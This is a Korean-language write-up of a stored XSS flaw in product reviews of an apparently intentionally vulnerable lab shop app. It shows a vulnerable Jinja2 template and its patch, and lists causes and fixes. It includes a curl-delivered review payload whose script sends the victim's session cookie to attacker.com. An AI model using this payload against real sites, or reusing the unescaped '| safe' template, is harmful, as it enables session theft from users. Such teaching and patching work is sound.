# Stored XSS — ShopPwn Write-up

## 개요
- **취약점:** Stored Cross-Site Scripting (CWE-79)
- **영향:** 피해자 브라우저에서 임의 JS 실행, 세션 탈취, 피싱
- **엔드포인트:** `POST /products/{product_id}/review`, `GET /products/{product_id}`

## 재현 방법

### 악성 스크립트 리뷰 등록
```bash
curl -X POST http://localhost:8000/products/1/review \
  -d "content=<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>"
```

### 피해자가 상품 페이지 조회 시 자동 실행
```bash
curl http://localhost:8000/products/1
# 응답 HTML에 스크립트 태그가 이스케이프 없이 포함되어 브라우저에서 실행됨
```

## 취약한 코드 (`app/templates/product_detail.html`)
```html
{% for review in reviews %}
<div style="border:1px solid #ddd;padding:10px;margin:5px 0;">
  {# 취약: | safe 필터 → HTML 이스케이프 없이 렌더링 (Stored XSS) #}
  {{ review.content | safe }}
</div>
{% endfor %}
```

## 패치 코드
```html
{% for review in reviews %}
<div style="border:1px solid #ddd;padding:10px;margin:5px 0;">
  {# 수정: | safe 필터 제거 → Jinja2 자동 이스케이프 적용 #}
  {{ review.content }}
</div>
{% endfor %}
```

## 원인 / 영향 / 대응
- **원인:** Jinja2의 `| safe` 필터를 사용하여 사용자 입력 HTML을 이스케이프 없이 렌더링
- **영향:** 세션 쿠키 탈취, 키로깅, 피싱 페이지 삽입, 웜 전파
- **대응:** `| safe` 필터 제거 (Jinja2 기본 자동 이스케이프 활용), 서버 측 입력 새니타이징 (bleach 등), Content-Security-Policy 헤더 설정
